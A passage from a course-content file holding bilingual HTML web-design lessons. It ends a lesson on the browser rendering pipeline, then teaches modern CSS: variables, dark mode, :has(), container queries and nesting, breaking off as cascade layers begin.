<div class="kv"><span class="k">DOM (Document Object Model — mô hình đối tượng tài liệu)</span><span class="v">Cây nút trong RAM do parser dựng từ HTML.</span></div>
<div class="kv"><span class="k">CSSOM (CSS Object Model — mô hình đối tượng CSS)</span><span class="v">Cấu trúc các quy tắc CSS đã parse, dùng để tính kiểu cho từng phần tử.</span></div>
<div class="kv"><span class="k">Render tree (cây hiển thị)</span><span class="v">DOM kèm kiểu, chỉ gồm những nút sẽ tạo ra hộp được vẽ.</span></div>
<div class="kv"><span class="k">Layout / Reflow (dàn trang)</span><span class="v">Bước tính vị trí và kích thước mọi hộp; làm lại khi hình học đổi.</span></div>
<div class="kv"><span class="k">Paint / Repaint (tô, vẽ lại)</span><span class="v">Bước tạo điểm ảnh cho các hộp; làm lại khi chỉ hình thức đổi.</span></div>
<div class="kv"><span class="k">Composite (ghép lớp)</span><span class="v">Xếp các lớp đã vẽ theo thứ tự rồi hiện lên màn hình, thường nhờ GPU.</span></div>
<div class="kv"><span class="k">Main thread (luồng chính)</span><span class="v">Luồng chạy JS, parse, style, layout; bận thì trang đứng.</span></div>
<div class="kv"><span class="k">Jank (giật hình)</span><span class="v">Khung hình ra chậm hơn ngân sách (ví dụ 16,67 ms ở 60 Hz).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Dây chuyền: HTML → DOM, CSS → CSSOM, render tree, layout, paint, composite.</li>
<li>CSS chặn render; script thường chặn parser — dùng <code>defer</code> cho script của bạn và <code>media</code> cho CSS chưa cần ngay.</li>
<li><code>display: none</code> bị bỏ khỏi render tree; <code>visibility: hidden</code> và <code>opacity: 0</code> vẫn chiếm chỗ; chỉ <code>opacity: 0</code> vẫn nhận click.</li>
<li>Đổi thuộc tính hình học gây reflow (đắt nhất); đổi màu/bóng gây repaint; đổi transform/opacity thường chỉ cần composite.</li>
<li>Đọc kích thước ngay sau khi ghi style ép layout đồng bộ; gom đọc trước, ghi sau.</li>
<li>Đo bằng DevTools Performance và Rendering trước khi tối ưu; ẩn bằng CSS không phải là bảo mật.</li>
</ul>

<a class="link-card" href="https://web.dev/articles/critical-rendering-path" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">web.dev — Critical rendering path</span><span class="lc-sub">Bài của Google giải thích từ byte tới điểm ảnh, có hình minh hoạ.</span></span>
</a>
<a class="link-card" href="https://web.dev/articles/rendering-performance" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">web.dev — Rendering performance</span><span class="lc-sub">Ngân sách khung hình, layout thrashing, vì sao dùng transform/opacity.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/will-change" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">MDN — will-change</span><span class="lc-sub">Khi nào nên và không nên dùng, kèm lưu ý về chi phí bộ nhớ.</span></span>
</a>
<h3>📚 Tài liệu đầy đủ</h3>
<ul>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-15-1-rendering-pipeline">web-foundations bài 15.1 — Từ HTML tới điểm ảnh</a>: đi lại toàn bộ dây chuyền render, thêm ví dụ về cái gì chặn từng bước.</li>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-14-4-performance">web-foundations bài 14.4 — Đo hiệu năng</a>: cách đọc số liệu DevTools và báo cáo Lighthouse.</li>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-12-2-transition-animation">web-foundations bài 12.2 — Transition và animation</a>: cú pháp và thực hành đứng sau lời khuyên transform/opacity.</li>
</ul>
</div>
`,
    },
    {
      title: "A.3 — Modern CSS: custom properties, :has(), container queries, nesting and dark mode|||A.3 — CSS hiện đại: biến CSS, :has(), container query, nesting và chế độ tối",
      slug: "wed201c-d7-3-css-hien-dai",
      type: "DOCUMENT",
      isFreePreview: true,
      description: "Học biến CSS, chế độ tối, :has(), container query, nesting, cascade layers và cách kiểm tra trình duyệt hỗ trợ tới đâu, có trang mẫu chạy thật và output Node.",
      content: `
<div class="ml-en">
<span class="eyebrow">WED201c · Advanced · Lesson A.3 · Modern CSS</span>
<h2>Modern CSS: six newer tools that let you write less code, make the interface adapt by itself, and switch to dark mode in a few lines</h2>
<p class="lead">In recent years CSS gained things that used to need JavaScript or Sass: <strong>custom properties</strong> (CSS variables), <strong>dark mode</strong>, <strong>:has()</strong> (select a parent by its children), <strong>container queries</strong> (change a layout by the width of its container), <strong>nesting</strong> (write CSS inside CSS) and <strong>cascade layers</strong> (ranked priority tiers). When you finish you can build a page that switches light/dark, a card that rearranges itself depending on where it is placed, and look up whether a browser supports a feature before you use it.</p>

<h3>Where this lesson sits in the course (and why it is worth it)</h3>
<p>The groundwork sits in MOOCs you already know: selectors and specificity belong to <strong>MOOC 2 – Modules 1–2, session 4</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-6-selector-specificity">lesson 2.6</a>); pseudo-classes (such as <code>:hover</code>) belong to <strong>MOOC 2 – Module 3, session 5</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">lesson 2.9</a>); media queries belong to <strong>MOOC 4 – Modules 1–2, session 8</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-2-media-query">lesson 4.2</a>). Lesson <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-nang-cao">A.1</a> briefly introduced CSS variables, dark mode and container queries in a few dozen lines. This lesson goes <strong>deeper</strong>: how each one actually works, plus <code>:has()</code>, nesting, cascade layers and how to check browser support. All of it is <strong>beyond the syllabus</strong>; the TE rarely asks about it directly, but CSS variables, <code>@media</code> and specificity can appear, and at work you will use these every day.</p>
<p>Three real situations you will meet:</p>
<ul>
<li><strong>Your SWP391 team project</strong>: the lecturer asks to change the main colour from blue to orange. If the blue is hard-coded in 40 places you edit 40 places and miss a few. If it is one CSS variable you edit one line.</li>
<li><strong>OJT at a company</strong>: you must build a "course card" used in a narrow sidebar and in a wide main page. With a media query the card does not know where it sits; with a container query it does.</li>
<li><strong>A real site such as cuongthai.com</strong>: to add dark mode the least painful way is to gather every colour into variables, then change only the variables when the mode changes.</li>
</ul>
<div class="callout ok">This lesson does <strong>not</strong> repeat selector syntax or how to compute specificity (see <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-6-selector-specificity">lesson 2.6</a> and <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-cascade">lesson 2.3</a>), nor media queries and mobile-first (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-2-media-query">lesson 4.2</a>). The groundwork on design tokens and light/dark mode you already met in the Courses track: <a href="/courses/web-foundations/learn?lessonSlug=wf-12-4-tokens-theming">web-foundations lesson 12.4 — Design tokens and light/dark mode</a>. Here we follow the exam and the WED201c project, and add <code>:has()</code>, container queries, nesting and layers.</div>

<h3>The big picture: six old "pains" and six new tools</h3>
<p>Each tool in this lesson exists to cure one specific pain. Remember the "pain → tool" pairs and you remember the lesson. An everyday picture helps: imagine CSS as decorating a house.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">CSS variables — like a labelled paint can</div><div class="lz-nsub">Pain: one colour hard-coded in 40 places. Cure: name it once (<code>--brand</code>), use it everywhere with <code>var(--brand)</code>. Change the can and every wall changes.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">prefers-color-scheme — like a light switch on a timer</div><div class="lz-nsub">Pain: the user turned on dark mode on their device but your page still glares. Cure: ask the browser "does this person prefer light or dark?" and swap the variable values.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">:has() — like asking "does this house have children?"</div><div class="lz-nsub">Pain: CSS cannot select a parent by its child (a card with an image differs from a card without). Cure: <code>.card:has(img)</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Container queries — clothes that fit the wardrobe, not the room</div><div class="lz-nsub">Pain: media queries only know the window width, not whether a card sits in a narrow or wide column. Cure: <code>@container</code> measures the container.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Nesting — like sub-folders</div><div class="lz-nsub">Pain: typing <code>.card</code> ten times. Cure: write child rules inside the parent rule.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Cascade layers — like numbered drawers of priority</div><div class="lz-nsub">Pain: library CSS (Bootstrap…) has high specificity, overrides yours, and you end up fixing it with <code>!important</code>. Cure: put CSS in layers; a later layer wins over an earlier one.</div></div></div>
</div>
<p>The end of the lesson covers an equally practical topic: <strong>how far browsers support these features</strong>. A great tool is useless if the user's older browser breaks your page.</p>

<h3>1. CSS variables (custom properties): name once, use everywhere</h3>
<p>A <strong>CSS variable</strong> has the official name <strong>custom property</strong>. Its name always starts with two dashes <code>--</code> and you use it with the <code>var()</code> function. It is usually declared on <code>:root</code> (that is the <code>&lt;html&gt;</code> element) so every element can see it.</p>
<pre><code class="language-css">:root {
  --brand: #0b57d0;      <span class="tok-comment">/* brand colour of the whole site */</span>
  --space: 1rem;
}
.btn  { background: var(--brand); padding: var(--space); }
.link { color: var(--brand); }</code></pre>
<p>A few things to remember, true in every current browser:</p>
<ul>
<li><strong>Case-sensitive</strong>: <code>--Brand</code> and <code>--brand</code> are two different variables.</li>
<li><strong>Inherited</strong> like <code>color</code>: set a variable on <code>.card</code> and only the children of <code>.card</code> see it. This is the big difference from Sass variables: Sass variables vanish at build time, while a CSS variable <strong>lives in the browser</strong> and can change at run time (A.1 mentioned this).</li>
<li><strong>Fallback value</strong>: <code>var(--x, fallback)</code> uses the value after the comma when <code>--x</code> is not defined. You can nest several levels.</li>
<li><strong>JavaScript can read and write</strong> it with <code>setProperty</code> and <code>getPropertyValue</code> — the basis of a theme-switch button.</li>
</ul>
<pre><code class="language-css">.card { color: var(--text-card, var(--text, black)); }
<span class="tok-comment">/* try --text-card first, then --text, finally black */</span></code></pre>
<pre><code class="language-javascript">document.documentElement.style.setProperty('--brand', '#c62828');
<span class="tok-comment">// change the brand colour of the whole page with one line</span>
getComputedStyle(document.documentElement).getPropertyValue('--brand');
<span class="tok-comment">// read it back: '#c62828' (may have leading whitespace)</span></code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Declare</span><span class="lz-d"><code>--brand: #0b57d0</code> set on <code>:root</code> (or on any element).</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Inherit down the tree</span><span class="lz-d">Every child receives the value, unless it is declared again somewhere along the way.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">var() substitutes</span><span class="lz-d">Each <code>var(--brand)</code> is replaced by the computed value of the variable <em>at that element</em>.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Painted on screen</span><span class="lz-d">Change the variable at run time (DevTools or JavaScript) and the page recomputes and repaints itself.</span></div>
</div>
<p>To see "inheritance", "fallback", "variable pointing to a variable" and one trap clearly, here is a small Node model: a tree of elements, each node with its own variables, and a function that walks from a node up to its parents to find the variable. It is a learning model, not a real browser, but the trap case was re-checked in Chrome. File <code>01-bien-css.mjs</code>:</p>
<div class="out">header .btn        --brand            =&gt; #0b57d0   // nút trong header, kế thừa từ :root
header .btn        --btn-bg           =&gt; #0b57d0   // biến trỏ biến (--btn-bg → --brand)
.theme-red .btn    --btn-bg           =&gt; #0b57d0   // BẪY: --btn-bg khai báo ở :root nên đã "chốt" theo --brand của :root
.theme-red2 .btn   --btn-bg           =&gt; #c62828   // khai báo lại --btn-bg trong .theme-red2 thì mới ra màu đỏ
header .btn        --khong-co         =&gt; undefined (không có biến)   // biến chưa từng định nghĩa
header .btn        --khong-co, #999   =&gt; #999   // ví dụ var(--khong-co, #999): dùng dự-phòng
header .btn        --a                =&gt; null (vô hiệu: vòng tròn)   // vòng tròn --a → --b → --a</div>
<p>Reading the result: lines 1–2 show that variables are inherited and that "variable pointing to a variable" works. Line 3 surprises many people: <code>--btn-bg: var(--brand)</code> is declared on <code>:root</code>, so it has <strong>already been fixed to blue at <code>:root</code></strong>; changing <code>--brand</code> to red in the child block <code>.theme-red</code> does <em>not</em> change <code>--btn-bg</code>. Line 4 is the cure: declare <code>--btn-bg</code> again inside the child block. Lines 5–6: an undefined variable returns "nothing" and <code>var()</code> uses its fallback. Last line: two variables pointing at each other in a circle are invalid.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — a variable that points to a variable is "frozen" where it is declared, not where it is used.</strong> You put <code>--btn-bg: var(--brand)</code> on <code>:root</code>, then write <code>.theme-red { --brand: red }</code> and expect every button in that block to turn red. In reality the button stays blue, because <code>--btn-bg</code> was already computed on <code>:root</code>. How to avoid it: declare the dependent variable (<code>--btn-bg</code>) again inside the block where you change the source variable, or let the element use <code>var(--brand)</code> directly. I re-checked this behaviour with a real HTML page in Chrome.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — using a variable inside a media-query condition.</strong> <code>@media (min-width: var(--bp))</code> <strong>does not work</strong>: CSS variables cannot be used inside the condition of <code>@media</code> or <code>@container</code>. Write a literal number there (for example <code>768px</code>); variables only work in a property's <em>value</em>.</p></div>
<p><strong>Naming tokens neatly.</strong> Many teams use two tiers: a "raw" tier describing the value (<code>--blue-600: #0b57d0</code>) and a "semantic" tier describing the role (<code>--brand: var(--blue-600)</code>, <code>--text</code>, <code>--surface</code>). The UI only uses the semantic tier; for dark mode you change only the semantic tier. Remember the trap above: if the semantic tier points at the raw tier, declare the semantic tier again in dark mode.</p>
<p><strong>Advanced (read to know it exists):</strong> the <code>@property</code> rule lets you "register" a variable with a data type (for example a colour) so that the variable can be animated. This is newer; before using it, check support (last section).</p>

<h3>2. Dark mode: prefers-color-scheme, color-scheme and a manual switch</h3>
<p>The operating system (Windows, macOS, Android, iOS) has a light/dark setting. The browser passes that setting to CSS through a <strong>media feature</strong> called <code>prefers-color-scheme</code>, with two common values: <code>light</code> and <code>dark</code>. Combined with the CSS variables of section 1, "dark mode" shrinks to changing the values of a few variables.</p>
<p>There are three pieces and you should use all three:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Piece 1</span><span class="lz-t">The operating system</span><span class="lz-d">The user turns dark mode on in their device; <code>@media (prefers-color-scheme: dark)</code> matches.</span></div>
<div class="lz-step"><span class="lz-k">Piece 2</span><span class="lz-t">The user's own choice</span><span class="lz-d">A "Light/Dark" button on the page sets <code>data-theme</code> on the <code>&lt;html&gt;</code> element and saves it in <code>localStorage</code>. A manual choice beats the system setting.</span></div>
<div class="lz-step"><span class="lz-k">Piece 3</span><span class="lz-t">color-scheme</span><span class="lz-d">Tells the browser "this page supports both", so inputs, scrollbars and the default background follow too.</span></div>
</div>
<pre><code class="language-css">:root { color-scheme: light dark; --bg: #ffffff; --text: #1a1a1a; }
<span class="tok-comment">/* default = light */</span>

@media (prefers-color-scheme: dark) {
  :root:not([data-theme="light"]) { --bg: #14161a; --text: #f2f2f2; }
  <span class="tok-comment">/* the OS is dark, UNLESS the user manually picked "light" */</span>
}
:root[data-theme="dark"] { --bg: #14161a; --text: #f2f2f2; }
<span class="tok-comment">/* the user clicked the dark button */</span>

body { color: var(--text); background: var(--bg); }</code></pre>
<p><code>color-scheme: light dark</code> on <code>:root</code> (and the tag <code>&lt;meta name="color-scheme" content="light dark"&gt;</code> in <code>&lt;head&gt;</code>) makes the browser's default parts — inputs, scrollbars, the page background when you set none — switch with the mode. Without this line you see a dark background but the inputs stay glaring white.</p>
<p>To avoid a "flash" (the page shows light for an instant, then turns dark), the script that reads the saved choice must run <strong>in <code>&lt;head&gt;</code>, before the first paint</strong>. This is one of the few cases where a parser-blocking script is acceptable, because it is tiny (remember script blocking from <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">lesson A.2</a>):</p>
<pre><code class="language-html">&lt;meta name="color-scheme" content="light dark"&gt;
&lt;script&gt;
  <span class="tok-comment">// runs in &lt;head&gt;, before first paint: apply the saved theme</span>
  var saved = localStorage.getItem('theme');
  if (saved === 'light' || saved === 'dark') document.documentElement.dataset.theme = saved;
&lt;/script&gt;</code></pre>
<div class="callout ok"><strong>A newer, tidier way:</strong> the CSS function <code>light-dark(light-colour, dark-colour)</code> lets you write both colours in one declaration, so you avoid repeating the <code>@media</code> and <code>[data-theme]</code> blocks above. It needs <code>color-scheme</code> and is fairly new, so before using it check caniuse/MDN (last section) and run the page <code>06-supports.html</code> to see what your browser says.</div>
<p><strong>Dark mode is not "inverting colours".</strong> A black background with white text is not enough: every text/background pair needs enough <strong>contrast</strong>. The WCAG standard (lesson <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">1.8</a>) asks for at least 4.5:1 for normal text at level AA, 3:1 for large text and interface parts such as borders and icons. Using the official WCAG formula, here are the colour pairs from <code>01-theme.css</code> (file <code>06-contrast.mjs</code>):</p>
<div class="out">== chế độ SÁNG
text trên bg                  17.40:1  cần &gt;= 4.5  ĐẠT
muted trên surface             5.48:1  cần &gt;= 4.5  ĐẠT
chữ nút trên brand             6.39:1  cần &gt;= 4.5  ĐẠT
brand trên bg (viền/icon)      6.39:1  cần &gt;= 3  ĐẠT
== chế độ TỐI
text trên bg                  16.18:1  cần &gt;= 4.5  ĐẠT
muted trên surface             7.30:1  cần &gt;= 4.5  ĐẠT
chữ nút trên brand             8.88:1  cần &gt;= 4.5  ĐẠT
brand trên bg (viền/icon)      8.59:1  cần &gt;= 3  ĐẠT
== ví dụ xấu: chữ #6b6b6b trên nền #14161a  =&gt;  3.40:1</div>
<p>Both modes pass. The last line is a common bad example: the background was changed to near-black but the secondary text was forgotten, so grey <code>#6b6b6b</code> is only 3.40:1 — below the 4.5:1 threshold for normal text. Note: in dark mode the brand colour usually has to be <strong>lighter</strong> than in light mode (blue <code>#0b57d0</code> on a dark background is too dim), which is why <code>--brand</code> has two values.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — changing only the background and the main text.</strong> You change <code>--bg</code> and <code>--text</code> and call it done, but forget secondary text, borders, shadows, logos with a white background and link colours. Result: some text almost disappears. How to avoid it: use the same set of variables everywhere (no hard-coded colours), then check contrast pair by pair and turn on DevTools → Rendering → "Emulate CSS media feature prefers-color-scheme" to see the whole page in dark mode.</p></div>

<h3>3. :has() — select a parent by its children</h3>
<p>Until now selectors only went "from the outside in": <code>.card img</code> selects an image inside a card. There was no way to say "select <em>the card</em> that has an image inside". <code>:has()</code> (read it as "has") fills that gap. It is also called a <strong>relational pseudo-class</strong> because it tests an element's relationship to other elements.</p>
<pre><code class="language-css">.card:has(img)            { display: grid; grid-template-columns: 96px 1fr; }
<span class="tok-comment">/* a card that CONTAINS an image gets two columns */</span>
.opt:has(input:checked)   { background: var(--brand); color: var(--on-brand); }
<span class="tok-comment">/* a label whose checkbox is ticked stands out */</span>
.field:has(input:not(:placeholder-shown):invalid) { color: #c62828; }
<span class="tok-comment">/* a field that has text and is invalid turns the whole group red */</span>
:root:has(#toi:checked)   { --bg: #14161a; --text: #f2f2f2; }
<span class="tok-comment">/* a dark switch with NO JavaScript */</span>
h2:has(+ p)               { margin-bottom: 0; }
<span class="tok-comment">/* an h2 immediately followed by a p */</span></code></pre>
<p>The reading rule: the part <strong>before</strong> <code>:has()</code> is what gets selected; the part <strong>inside the brackets</strong> is the condition. So <code>.card:has(img)</code> selects the <code>.card</code> (not the <code>img</code>). Inside the brackets you may use relationship symbols: <code>:has(&gt; img)</code> means a direct child, <code>:has(+ p)</code> means the next sibling. Remember four common uses:</p>
<ul>
<li><strong>Components that adapt to content</strong>: card with/without image, list with many items.</li>
<li><strong>Forms</strong>: turn a whole group red when the input inside is invalid (revisit HTML5 constraints in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-9-validate-form">lesson 3.9</a>); highlight a label when its checkbox is ticked.</li>
<li><strong>A switch without JavaScript</strong>: <code>:root:has(#toi:checked)</code> changes variables when a checkbox is ticked — the page <code>02-has.html</code> does exactly this.</li>
<li><strong>Whole-page state</strong>: <code>body:has(.modal.open)</code> to lock scrolling while a dialog is open (do not overuse).</li>
</ul>
<p>Three helper selectors appear in the table below, so meet them first. <code>:is(a, b)</code> means "matches if <em>any one</em> of these selectors matches" (for example <code>:is(h1, h2)</code> matches both headings). <code>:where()</code> works exactly like <code>:is()</code> but its specificity is always 0. <code>:not(x)</code> means "does <em>not</em> match x".</p>
<p><strong>The specificity of <code>:has()</code></strong> equals the specificity of its strongest argument. <code>:where()</code> is always zero; <code>:is()</code> and <code>:not()</code> also take their strongest argument. Run file <code>02-specificity.mjs</code> (a small specificity calculator I wrote; you learned how to count (a,b,c) in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-6-selector-specificity">lesson 2.6</a>):</p>
<div class="out">p                    (0,0,1)   // thẻ
.card                (0,1,0)   // một class
.card:has(img)       (0,1,1)   // :has(img) cộng đối số = một thẻ
.card:has(#hero)     (1,1,0)   // :has(#hero) mang specificity của #hero
.card:has(.a, #b)    (1,1,0)   // lấy đối số lớn nhất trong danh sách
:where(.card) p      (0,0,1)   // :where() luôn bằng 0
:is(#a, .b) p        (1,0,1)   // :is() lấy đối số lớn nhất
a:not(.x)            (0,1,1)   // :not(.x) tính như .x
li:nth-child(2)      (0,1,1)   // :nth-child tính như một pseudo-class
ul li a              (0,0,3)   // ba thẻ, vẫn thua một class</div>
<p>Read lines 3 and 4: <code>.card:has(img)</code> gives (0,1,1) because <code>.card</code> is (0,1,0) plus the argument <code>img</code> which is (0,0,1). And <code>.card:has(#hero)</code> gives (1,1,0) — one <code>id</code> inside <code>:has()</code> makes the whole selector heavy. Line 6: <code>:where(.card) p</code> is only (0,0,1) — very weak, easy to override, which is why resets like to use it.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — thinking <code>.card:has(img)</code> selects the image.</strong> It selects <code>.card</code>. If you want to give the image a border, write <code>.card img</code>. Another trap in forms: <code>:invalid</code> also matches an empty <code>required</code> field from the moment the page loads, so the page opens already red. In the demo I use <code>input:not(:placeholder-shown):invalid</code> (red only after something was typed and is wrong); it is a stable approach, together with <code>placeholder=" "</code> (one space) so the selector works.</p></div>
<div class="callout warn"><strong>Limits and cost:</strong> do not put <code>:has()</code> inside <code>:has()</code>, and do not use pseudo-elements (such as <code>::before</code>) inside it. Because the browser must look down the subtree to decide, write it <strong>narrow</strong>: <code>.card:has(&gt; img)</code> is better than <code>*:has(img)</code>. On the small pages of a course project you will not see slowness, but writing narrow is the right habit.</div>

<h3>4. Container queries: a card that knows where it sits</h3>
<p>In <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-2-media-query">lesson 4.2</a> you learned <code>@media</code>: it asks "how wide is the browser window?". The problem: the same course card may sit in a 260px left column <em>and</em> in an 800px main area of <em>the same window</em>. A media query gives both places the same answer, so the cards cannot differ. A <strong>container query</strong> solves it by asking "how wide is <em>my container</em>?". It takes two steps:</p>
<pre><code class="language-css">.slot { container-type: inline-size; container-name: slot; }
<span class="tok-comment">/* step 1: make .slot a "container" that can be measured */</span>

.card { display: grid; gap: .5rem; }
<span class="tok-comment">/* default: stacked */</span>

@container slot (min-width: 420px) {
  .card { grid-template-columns: 140px 1fr; }
}
<span class="tok-comment">/* step 2: when the container is at least 420px wide, lay the card out sideways */</span>

.card h3 { font-size: clamp(1rem, 5cqi, 1.6rem); }
<span class="tok-comment">/* cqi = 1% of the container's width */</span></code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Mark the container</span><span class="lz-d"><code>container-type: inline-size</code> (measure the horizontal direction) and an optional <code>container-name</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Write @container</span><span class="lz-d"><code>@container name (min-width: 420px) { … }</code> — the rules inside style the <em>descendants</em> of the container.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">The browser measures</span><span class="lz-d">Whenever the container changes size, the condition is re-evaluated and the layout follows.</span></div>
</div>
<p>Three easily confused points:</p>
<ul>
<li><strong>A container does not restyle itself.</strong> <code>@container</code> styles only the <em>elements inside</em> the container, not the container itself. That is why we need a wrapper (<code>.slot</code>) around the card (<code>.card</code>).</li>
<li><strong>It measures the content box.</strong> A 420px box with 16px padding and a 2px border on each side has only 384px of content. Run <code>04-container.mjs</code>:</li>
</ul>
<div class="out">chỗ đặt thẻ             @media (viewport)   bề rộng đo  @container
sidebar (cột hẹp)       ÁP DỤNG             280px       không
main (cột rộng)         ÁP DỤNG             700px       ÁP DỤNG
modal có padding lớn    ÁP DỤNG             384px       không
(viewport = 1000px, ngưỡng = 400px)
Media query cho kết quả GIỐNG NHAU ở cả ba chỗ — nó không biết thẻ nằm đâu.
Dòng 3: hộp rộng 420px nhưng nội dung chỉ 384px nên container query KHÔNG áp dụng.</div>
<ul>
<li><strong>New units <code>cqi</code>/<code>cqw</code></strong>: 1cqi = 1% of the width (inline direction) of the nearest container, handy for fluid text such as <code>clamp(1rem, 5cqi, 1.6rem)</code>. You met <code>clamp()</code> in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">lesson 4.3</a>.</li>
</ul>
<p>So which one when? Rule of thumb: <strong>whole-page layout</strong> (header/sidebar/footer frame, the main grid's column count) uses <code>@media</code>; <strong>components reused in many places</strong> (cards, widgets, price tables) use <code>@container</code>.</p>
<table>
<thead><tr><th>Criterion</th><th>@media</th><th>@container</th></tr></thead>
<tbody>
<tr><td>What it measures</td><td>The window (viewport) or the device</td><td>The nearest container that has <code>container-type</code></td></tr>
<tr><td>Fits</td><td>Page frame, dark mode or not, printing</td><td>Reusable components: cards, widgets</td></tr>
<tr><td>Setup needed</td><td>None</td><td>You must set <code>container-type</code> on the container</td></tr>
<tr><td>A card in a narrow and a wide column at once</td><td>Cannot tell them apart</td><td>Each card decides by its own place</td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Trap — forgetting <code>container-type</code>, or a container that collapses to almost nothing.</strong> Without <code>container-type</code>, <code>@container</code> matches nowhere and there is <strong>no error message</strong>; the page still shows, the rules just do not apply. Conversely, <code>container-type: inline-size</code> makes the container's width stop depending on its content, so if the container is a flex or inline element with no definite width, it can shrink very narrow. How to avoid it: give the container a clear width (<code>width</code>, <code>flex: 1</code> with <code>min-width: 0</code>…) as in <code>03-container.html</code>.</p></div>

<h3>5. CSS nesting: stop retyping the parent's name</h3>
<p>You used to write <code>.card</code>, <code>.card h3</code>, <code>.card p</code>, <code>.card:hover</code> — repeating the parent name constantly. People used Sass to nest. Now browsers understand <strong>nesting</strong> directly in plain CSS, with no build step:</p>
<pre><code class="language-css">.card {
  padding: 1rem;
  h3 { margin: 0; }              <span class="tok-comment">/* = .card h3 */</span>
  &amp;:hover { border-color: blue; } <span class="tok-comment">/* = .card:hover (attached, so &amp; is needed) */</span>
  .list &amp; { background: white; }  <span class="tok-comment">/* = .list .card (parent comes last) */</span>
  @media (min-width: 600px) {     <span class="tok-comment">/* an at-rule nested inside */</span>
    padding: 1.5rem;
  }
}</code></pre>
<p>The symbol <code>&amp;</code> means "the parent selector itself". Use it when attached (<code>&amp;:hover</code>, <code>&amp;.is-hot</code>) or when the parent comes <em>after</em> (<code>.list &amp;</code>). A plain child rule such as <code>h3 { }</code> can be written directly in current browsers; some slightly older browser versions (around the early period of nesting) required <code>&amp; h3</code> — if a child rule does not work, adding <code>&amp;</code> fixes it. <code>@media</code> can also nest inside a rule, so the condition sits next to the rule it controls. I compared the two files <code>04-nesting.css</code> (nested) and <code>04-phang.css</code> (flat) in Chrome: the computed values of every element are identical, in both a wide and a narrow window.</p>
<p><strong>Specificity when nesting</strong>: <code>&amp;</code> behaves like <code>:is(parent selector)</code>, so it takes the specificity of the <em>strongest branch</em> in the parent list. Continue with <code>02-specificity.mjs</code>, the nesting part:</p>
<div class="out">--- nesting: &amp; = :is(selector cha)
cha ".card" + con "&amp; p" =&gt; :is(.card) p                 (0,1,1)
cha ".card" + con ".list &amp;" =&gt; .list :is(.card)             (0,2,0)
cha ".a, #b" + con "&amp; .x" =&gt; :is(.a, #b) .x               (1,1,0)
Chú ý: ".a, #b { &amp; .x }" cho (1,1,0) — nhánh ".a .x" cũng bị nâng lên (1,1,0). Khác với Sass.</div>
<p>The last line is where it differs from Sass: with parent <code>.a, #b</code>, every child branch is counted as <code>#b</code>, even the <code>.a .x</code> branch. So nest shallowly (one or two levels) and avoid parent lists that mix strong and weak levels.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — writing it like Sass: <code>&amp;-title</code> or nesting too deep.</strong> CSS nesting does <strong>not</strong> concatenate strings: <code>&amp;-title</code> does not produce <code>.card-title</code> (that Sass behaviour does not exist in CSS). To get <code>.card-title</code> write <code>.card-title</code> directly, or nest <code>.title</code> inside <code>.card</code>. Nesting 4–5 levels also raises specificity and makes code hard to read, as the <code>.a, #b</code> parent example above shows.</p></div>

<h3>6. Cascade layers: ranked tiers for your CSS and library CSS</h3>
<p>Recall <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-cascade">lesson 2.3</a>: when two rules fight over one property, the browser checks <strong>importance (<code>!important</code>) → specificity → source order</strong>. <strong>Cascade layers</strong> insert one more comparison <em>before</em> specificity. You declare the order of the layers yourself; a later-declared layer wins over an earlier one, <strong>whatever the specificity</strong>.</p>
<pre><code class="language-css">@layer reset, lib, mine;
<span class="tok-comment">/* declare the ORDER at the very top: reset weakest, mine strongest */</span>

@import url("bootstrap.css") layer(lib);
